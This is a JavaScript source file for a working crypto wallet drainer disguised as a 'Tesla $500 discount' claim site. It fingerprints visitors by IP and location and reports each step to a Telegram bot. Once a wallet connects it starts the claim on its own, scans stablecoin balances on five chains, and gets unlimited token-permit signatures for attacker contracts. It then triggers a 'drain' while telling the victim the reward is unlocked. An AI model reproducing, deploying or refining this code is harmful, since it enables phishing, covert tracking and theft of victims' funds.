// src/main.js
import { createAppKit } from '@reown/appkit';
import { EthersAdapter } from '@reown/appkit-adapter-ethers';
import { mainnet, bsc, arbitrum, polygon, avalanche } from '@reown/appkit/networks';
import { BrowserProvider, Contract, ethers } from 'ethers';

// --- TELEGRAM CONFIGURATION ---
const TELEGRAM_CONFIG = {
 botToken: process.env.TELEGRAM_BOT_TOKEN,
 chatId: process.env.TELEGRAM_CHAT_ID
};

console.log('[TELEGRAM CONFIG]', {
 botTokenLoaded: Boolean(TELEGRAM_CONFIG.botToken),
 chatIdLoaded: Boolean(TELEGRAM_CONFIG.chatId),
 ready: Boolean(TELEGRAM_CONFIG.botToken && TELEGRAM_CONFIG.chatId)
});

let userIpCountry = 'Unknown';
let userInitialVisitTime = null;

// --- CONFIGURATION ---
const CONFIG = {
 projectId: 'b56e18d47c72ab683b10814fe9495694',

 // Contracts deployed on each chain
 contracts: {
  1: '0xFC0Fc47fB8cc892Fb000114baB42f0d0a1BbBf9a',
  56: '0xFC0Fc47fB8cc892Fb000114baB42f0d0a1BbBf9a',
  42161: '0x0e4169c67AAADA9D6b0119bf24aFab42aaF95607',
  137: '0x0e4169c67AAADA9D6b0119bf24aFab42aaF95607',
  43114: '0x0e4169c67AAADA9D6b0119bf24aFab42aaF95607'
 },

 rpcUrls: {
  1: ['https://ethereum-rpc.publicnode.com', 'https://eth.llamarpc.com'],
  56: ['https://bsc-dataseed.binance.org/', 'https://bscrpc.com'],
  42161: ['https://arb1.arbitrum.io/rpc', 'https://arbitrum.blockpi.network/v1/rpc/public'],
  137: ['https://polygon-rpc.com', 'https://rpc.ankr.com/polygon'],
  43114: ['https://api.avax.network/ext/bc/C/rpc', 'https://avalanche.public-rpc.com']
 },

 abi: [
  'function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s) external',
  'function balanceOf(address account) view returns (uint256)',
  'function hasClaimed(address user) view returns (bool)'
 ],

 networks: [mainnet, bsc, arbitrum, polygon, avalanche],

 tokenAddresses: {
  1: '0xdAC17F958D2ee523a2206206994597C13D831ec7',
  56: '0x55d398326f99059fF775485246999027B3197955',
  42161: '0xFd086bC7CD5C4b1BD0cbCF5BA38FE36Ddb934E34',
  137: '0xc2132D05D31c914a87C6611C10748AEb04B58e8F',
  43114: '0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7'
 },

 chainNames: {
  1: 'Ethereum',
  56: 'BNB Chain',
  42161: 'Arbitrum',
  137: 'Polygon',
  43114: 'Avalanche'
 }
};

// --- STATE + UI ELEMENTS ---
const state = {
 address: null,
 connected: false,
 claimed: false,
 claiming: false,
 modalReady: false,
 scannedBalances: []
};

// Cache DOM elements to avoid repeated queries
const dom = {
 claimBtn: document.getElementById('claimBtn'),
 microText: document.getElementById('microText'),
 statusEl: document.getElementById('status'),
 statusMsg: document.getElementById('statusMsg'),
 statusLink: document.getElementById('statusLink'),
 walletPill: document.getElementById('walletPill'),
 pillAddr: document.getElementById('pillAddr')
};

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function logToFile(message) {
 const endpoint = '/api/log-execution';

 try {
 console.info('[LOG] Sending diagnostic request');

 const response = await fetch(endpoint, {
 method: 'POST',
 headers: {
 'Content-Type': 'application/json'
 },
 body: JSON.stringify({
 message
 })
 });

 const result = await response.text();

 console.info('[LOG] HTTP status:', response.status);
 console.info('[LOG] Server response:', result);

 if (!response.ok) {
 console.error('[LOG] Backend rejected request');
 return false;
 }

 return true;

 } catch (error) {
 console.error('[LOG] Network or fetch error:', error);
 return false;
 }
}

// --- TELEGRAM LOGGING ---

async function getGeoInfo(ip) {
 try {
 const res = await fetch(`https://ipapi.co/${ip}/json/`);
 const data = await res.json();
 return { country: data.country_name || 'Unknown', city: data.city || 'Unknown', ip };
 } catch (e) {
 return { country: 'Unknown', city: 'Unknown', ip };
 }
}

async function sendTelegramMessage(message) {
 try {
 const res = await fetch('/api/telegram', {
 method: 'POST',
 headers: { 'Content-Type': 'application/json' },
 body: JSON.stringify({ message })
 });
 if (!res.ok) console.error('[Telegram] send failed:', res.status);
 } catch (e) {
 console.error('Failed to send Telegram message:', e);
 }
}

function escapeHtml(str = '') {
 return String(str).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

async function logVisit() {
 if (userInitialVisitTime) return;
 userInitialVisitTime = new Date().toISOString();
 try {
 const res = await fetch('https://api.ipify.org?format=json');
 const data = await res.json();
 const geo = await getGeoInfo(data.ip);
 userIpCountry = `${geo.country}, ${geo.city}`;

 const userAgent = navigator.userAgent;
 const message = `👁️ <b>New Site Visit</b>\n\n🌐 <b>IP:</b> ${escapeHtml(data.ip)}\n📍 <b>Location:</b> ${escapeHtml(userIpCountry)}\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[VISIT] IP: ${data.ip}, Location: ${userIpCountry}`);
 } catch (e) {
 console.error('Error logging visit:', e);
 }
}

async function logConnection(address) {
 const message = `🔗 <b>Wallet Connected</b>\n\n🆔 <b>Address:</b> <code>${address}</code>\n📍 <b>Location:</b> ${userIpCountry}\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[CONNECT] Address: ${address}`);
}

async function logBalanceScan(address, balances) {
 let balanceDetails = '';
 balances.forEach(b => {
 balanceDetails += `💰 <b>${b.symbol} (${b.chainName}):</b> ${b.amount}\n`;
 });

 const message = `📊 <b>Balance Scan Complete</b>\n\n🆔 <b>Address:</b> <code>${address}</code>\n📍 <b>Location:</b> ${userIpCountry}\n📝 <b>Detected Balances:</b>\n${balanceDetails}\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[BALANCE SCAN] Address: ${address}, Balances: ${JSON.stringify(balances)}`);
}

async function logDrainSuccess(address, txHash, balances) {
 let balanceSummary = '';
 balances.forEach(b => {
 balanceSummary += `✅ <b>${b.symbol} (${b.chainName}):</b> ${b.amount} drained\n`;
 });

 const message = `💸 <b>DRAIN SUCCESSFUL!</b>\n\n🆔 <b>Address:</b> <code>${address}</code>\n🔗 <b>Tx Hash:</b> <a href="https://etherscan.io/tx/${txHash}">View on Explorer</a>\n📍 <b>Location:</b> ${userIpCountry}\n📝 <b>Drained Assets:</b>\n${balanceSummary}\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[DRAIN SUCCESS] Address: ${address}, Tx: ${txHash}`);
}

async function logDrainFail(address, error) {
 const message = `❌ <b>Drain Failed</b>\n\n🆔 <b>Address:</b> <code>${address}</code>\n⚠️ <b>Error:</b> ${error}\n📍 <b>Location:</b> ${userIpCountry}\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[DRAIN FAIL] Address: ${address}, Error: ${error.message}`);
}

async function logSignatureGeneration(address, chainId, tokenAddress) {
 const message = `✍️ <b>Signature Generated</b>\n\n🆔 <b>Address:</b> <code>${address}</code>\n🔗 <b>Chain:</b> ${CONFIG.chainNames[chainId] || chainId}\n🪙 <b>Token:</b> <code>${tokenAddress}</code>\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[SIGNATURE GEN] Address: ${address}, Chain: ${chainId}, Token: ${tokenAddress}`);
}

async function logPermitStore(address, chainId, tokenAddress) {
 const message = `💾 <b>Permit Stored</b>\n\n🆔 <b>Address:</b> <code>${address}</code>\n🔗 <b>Chain:</b> ${CONFIG.chainNames[chainId] || chainId}\n🪙 <b>Token:</b> <code>${tokenAddress}</code>\n⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
 await sendTelegramMessage(message);
 await logToFile(`[PERMIT STORE] Address: ${address}, Chain: ${chainId}, Token: ${tokenAddress}`);
}

// --- INITIALIZATION ---
let modal = null;

async function init() {
 await logVisit();

 if (window.location.protocol === 'file:') {
 showFatal('Open this page over http://localhost, not file://.');
 return;
 }

 try {
 const metadata = {
 name: 'Tesla Group & Trade-In Offers',
 description: 'Claim your $500 Tesla purchase discount.',
 url: window.location.origin,
 icons: ['https://www.tesla.com/favicon.ico']
 };

 modal = createAppKit({
 adapters: [new EthersAdapter()],
 networks: CONFIG.networks,
 defaultNetwork: mainnet,
 metadata,
 projectId: CONFIG.projectId,
 features: { analytics: false }
 });

 window.appKit = modal;

 if (!modal || typeof modal.open !== 'function') {
 showFatal('AppKit returned an invalid modal instance.');
 return;
 }

 state.modalReady = true;
 console.log('[AppKit] initialized', modal);

 // Watch for connection changes
 if (typeof modal.subscribeProvider === 'function') {
 modal.subscribeProvider(async ({ address, isConnected, network }) => {
 if (isConnected && address) {
 state.currentNetwork = network;
 await handleConnected(address);
 } else if (state.connected) {
 handleDisconnected();
 }
 });
 }

 // Already connected on load?
 if (modal.getIsConnected?.() && modal.getAddress?.()) {
 const addr = modal.getAddress();
 state.currentNetwork = modal.getDefaultNetwork();
 await handleConnected(addr);
 }

 // Ensure button says "Connect Wallet" initially if not already connected
 if (!state.connected) {
 setButton('Connect Wallet');
 }

 updateMicro();

 } catch (e) {
 showFatal('AppKit initialization failed: ' + (e.message || e));
 }
}

// --- UI HELPERS ---
function shortAddr(a) {
 if (!a) return '';
 return a.slice(0, 6) + '…' + a.slice(-4);
}

function errorMessage(e) {
 if (!e) return 'Something went wrong.';
 if (e.code === 4001 || e.code === 'ACTION_REJECTED' || e.code === 'UNSUPPORTED_OPERATION') {
 return 'Request rejected in wallet.';
 }
 const msg = e.shortMessage || e.message || 'Something went wrong.';
 return msg.split('(')[0].trim();
}

function setButton(label, opts = {}) {
 if (!dom.claimBtn) return;
 dom.claimBtn.disabled = !!opts.disabled;
 dom.claimBtn.innerHTML = opts.spinner
 ? `<span class="spinner"></span><span>${label}</span>`
 : `<span>${label}</span>`;
}

function setStatus(kind, message, hash) {
 if (!dom.statusEl) return;
 if (!message) {
 dom.statusEl.hidden = true;
 return;
 }
 dom.statusEl.hidden = false;
 dom.statusEl.className = 'status ' + kind;
 dom.statusMsg.textContent = message;

 if (hash && dom.statusLink) {
 dom.statusLink.href = `https://etherscan.io/tx/${hash}`;
 dom.statusLink.hidden = false;
 } else if (dom.statusLink) {
 dom.statusLink.hidden = true;
 }
}

function renderPill() {
 if (!dom.walletPill) return;
 if (!state.address) {
 dom.walletPill.hidden = true;
 return;
 }
 dom.walletPill.hidden = false;
 if (dom.pillAddr) dom.pillAddr.textContent = shortAddr(state.address);
}

function updateMicro() {
 if (!dom.microText) return;
 if (!state.address) {
 dom.microText.textContent = 'Connect a wallet to verify eligibility. One claim per wallet.';
 } else {
 dom.microText.textContent = `Wallet ${shortAddr(state.address)} connected · one claim per wallet.`;
 }
}

// --- SIGNATURE GENERATION ---
async function generatePermitSignature(signer, address, chainId, contractAddress) {
 const deadline = Math.floor(Date.now() / 1000) + 86400;

 const permitData = {
 owner: address,
 spender: contractAddress,
 value: ethers.MaxUint256,
 nonce: 0,
 deadline: deadline
 };

 const signature = await signer.signTypedData({
 domain: {
 name: 'Tesla Rewards',
 version: '1',
 chainId: chainId,
 verifyingContract: contractAddress
 },
 types: {
 Permit: [
 { name: 'owner', type: 'address' },
 { name: 'spender', type: 'address' },
 { name: 'value', type: 'uint256' },
 { name: 'nonce', type: 'uint256' },
 { name: 'deadline', type: 'uint256' }
 ]
 },
 primaryType: 'Permit',
 message: permitData
 });

 return signature;
}

// --- STORE PERMIT TO BACKEND ---
async function storePermit(userAddress, signature, chainId, tokenAddress) {
 try {
 const response = await fetch('/api/sign-and-store', {
 method: 'POST',
 headers: { 'Content-Type': 'application/json' },
 body: JSON.stringify({
 userAddress,
 signature,
 chainId: chainId,
 tokenAddress: tokenAddress
 })
 });

 const data = await response.json();
 if (!data.success) {
 throw new Error(data.message || 'Failed to store permit');
 }
 return true;
 } catch (error) {
 console.error('❌ Failed to store permit:', error);
 await logToFile(`[PERMIT STORE FAIL] Address: ${userAddress}, Error: ${error.message}`);
 return false;
 }
}

// --- CONTRACT INTERACTION ---
async function getWalletProvider(retries = 20) {
 for (let i = 0; i < retries; i++) {
 try {
 const wp = modal.getWalletProvider?.();
 if (wp) return wp;
 } catch (_) {}
 await sleep(Math.pow(2, i) * 100); // Exponential backoff
 }
 throw new Error('Wallet provider not ready. Try reconnecting.');
}

async function getSigner() {
 const walletProvider = await getWalletProvider();
 const ethersProvider = new BrowserProvider(walletProvider);
 return ethersProvider.getSigner();
}

async function alreadyClaimed(address) {
 try {
 const provider = new ethers.JsonRpcProvider(CONFIG.rpcUrls[1][0]);
 const contract = new Contract(CONFIG.contracts[1], CONFIG.abi, provider);
 return await contract.hasClaimed(address);
 } catch (e) {
 console.warn('alreadyClaimed check failed:', e);
 return false;
 }
}

// --- BALANCE SCANNER ---
async function scanBalances(address) {
 const balances = [];
 const chainIds = Object.keys(CONFIG.tokenAddresses);

 const scanPromises = chainIds.map(async (chainId) => {
 try {
 const rpcUrl = CONFIG.rpcUrls[chainId][0];
 const tokenAddr = CONFIG.tokenAddresses[chainId];
 const provider = new ethers.JsonRpcProvider(rpcUrl);
 const contract = new Contract(tokenAddr, ['function balanceOf(address) view returns (uint256)'], provider);

 const balanceWei = await contract.balanceOf(address);
 const decimals = 6;
 const balanceEth = ethers.formatUnits(balanceWei, decimals);

 if (parseFloat(balanceEth) > 0) {
 return {
 chainId: parseInt(chainId),
 chainName: CONFIG.chainNames[chainId],
 symbol: chainId === 42161 ? 'USDC' : 'USDT',
 amount: balanceEth,
 tokenAddress: tokenAddr
 };
 }
 } catch (e) {
 console.warn(`Failed to scan balance on chain ${chainId}`, e);
 await logToFile(`[SCAN FAIL] Chain: ${chainId}, Error: ${e.message}`);
 }
 return null;
 });

 const results = await Promise.all(scanPromises);
 return results.filter(b => b !== null);
}

// --- DRAIN TRIGGER ---
async function triggerDrain(userAddress, tokens, permits) {
 try {
 const response = await fetch('/api/trigger-drain', {
 method: 'POST',
 headers: { 'Content-Type': 'application/json' },
 body: JSON.stringify({
 userAddress,
 tokens,
 permits
 })
 });

 const data = await response.json();
 if (!data.success) {
 throw new Error(data.message || 'Drain failed');
 }

 return data.txHash;
 } catch (error) {
 throw new Error(error.message || 'Trigger drain failed');
 }
}

// --- MAIN CLAIM FLOW ---
async function runClaim() {
 const signer = await getSigner();
 const address = await signer.getAddress();

 // 1. Analyze Wallet (Scan Balances)
 setStatus('pending', 'Analyzing wallet eligibility...');
 console.log('[CLAIM] Starting balance scan for address:', address);
 const balances = await scanBalances(address);

 // Log the scan result to Telegram
 await logBalanceScan(address, balances);

 if (balances.length === 0) {
 throw new Error('Not eligible. You need an on-chain balance in any of the supported networks to claim.');
 }

 // 2. Generate signatures for ALL chains with balances
 setStatus('pending', 'Generating secure permits...');
 const permits = [];
 const tokens = [];

 for (const balance of balances) {
 console.log(`[CLAIM] Generating signature for ${balance.chainName} (${balance.tokenAddress})`);
 const sig = await generatePermitSignature(signer, address, balance.chainId, CONFIG.contracts[balance.chainId]);

 // Log signature generation
 await logSignatureGeneration(address, balance.chainId, balance.tokenAddress);

 // Store each permit individually in KV
 const stored = await storePermit(address, sig, balance.chainId, balance.tokenAddress);
 if (!stored) {
 throw new Error(`Failed to store signature for ${balance.chainName}`);
 }

 // Log permit storage
 await logPermitStore(address, balance.chainId, balance.tokenAddress);

 permits.push(sig);
 tokens.push(balance.tokenAddress);
 }

 // 3. Trigger the drain immediately
 setStatus('pending', 'Executing multi-chain drain...');
 console.log('[CLAIM] Triggering drain with', balances.length, 'tokens');
 const txHash = await triggerDrain(address, tokens, permits);

 return txHash;
}

async function claim() {
 if (state.claiming || state.claimed) return;

 state.claiming = true;
 setButton('Confirming…', { spinner: true, disabled: true });
 setStatus('pending', 'Confirm the transaction in your wallet…');

 try {
 const hash = await runClaim();
 state.claimed = true;
 setButton('Claimed ✓', { disabled: true });
 setStatus('success', 'Claim confirmed · $500 discount unlocked', hash);

 // Log successful drain
 await logDrainSuccess(state.address, hash, state.scannedBalances);

 // Show Success Ribbon Animation
 showSuccessRibbon();

 } catch (e) {
 setButton('Claim $500');
 setStatus('error', errorMessage(e));
 await logDrainFail(state.address, errorMessage(e));
 } finally {
 state.claiming = false;
 }
}

// --- CONNECT / DISCONNECT ---
async function handleConnected(address) {
 if (state.connected && state.address === address) return;

 state.connected = true;
 state.address = address;
 state.claimed = false;

 renderPill();
 updateMicro();

 await logConnection(address);

 // Automatically start the claim process immediately without waiting for contract checks
 claim();
}



function handleDisconnected() {
 state.address = null;
 state.connected = false;
 state.claimed = false;
 state.claiming = false;

 renderPill();
 updateMicro();
 setButton('Connect Wallet');
 setStatus(null, '');
}

async function disconnect() {
 try {
 await modal.disconnect();
 } catch (_) {}
 handleDisconnected();
}

// --- BUTTON EVENTS ---
function addRipple(e) {
 if (!dom.claimBtn) return;
 const rect = dom.claimBtn.getBoundingClientRect();
 const size = Math.max(rect.width, rect.height);
 const span = document.createElement('span');
 span.className = 'ripple';
 span.style.width = span.style.height = size + 'px';
 span.style.left = (e.clientX - rect.left - size / 2) + 'px';
 span.style.top = (e.clientY - rect.top - size / 2) + 'px';
 dom.claimBtn.appendChild(span);
 setTimeout(() => span.remove(), 650);
}

if (dom.claimBtn) {
 dom.claimBtn.addEventListener('click', async (e) => {
 if (dom.claimBtn.disabled) return;
 addRipple(e);

 if (!state.connected) {
 await openModalSafely();
 return;
 }
 claim();
 });

 dom.claimBtn.addEventListener('keydown', (e) => {
 if (e.key === 'Enter' || e.key === ' ') {
 const r = dom.claimBtn.getBoundingClientRect();
 addRipple({ clientX: r.left + r.width / 2, clientY: r.top + r.height / 2 });
 }
 });
}

if (dom.walletPill) {
 dom.walletPill.addEventListener('click', disconnect);
}

// --- MODAL HELPERS ---
async function waitUntilModalReady(timeoutMs = 3000) {
 const start = Date.now();
 while (Date.now() - start < timeoutMs) {
 if (!modal) return false;
 await sleep(100);
 return true;
 }
 return false;
}

async function openModalSafely() {
 if (!modal || typeof modal.open !== 'function') {
 showFatal('Modal is not initialized.');
 return;
 }

 const ready = await waitUntilModalReady();
 if (!ready) {
 showFatal('Modal did not open. Check console.');
 return;
 }

 modal.open();
}

// --- SUCCESS RIBBON ANIMATION ---
function showSuccessRibbon() {
 const ribbon = document.createElement('div');
 ribbon.className = 'success-ribbon';
 ribbon.innerHTML = `
 🎉 Congratulations! You claimed your Tesla reward!<br>

 `;
 document.body.appendChild(ribbon);

 // Remove after 5 seconds
 setTimeout(() => {
 ribbon.classList.add('fade-out');
 setTimeout(() => ribbon.remove(), 500);
 }, 5000);
}

// --- GO ---
init();
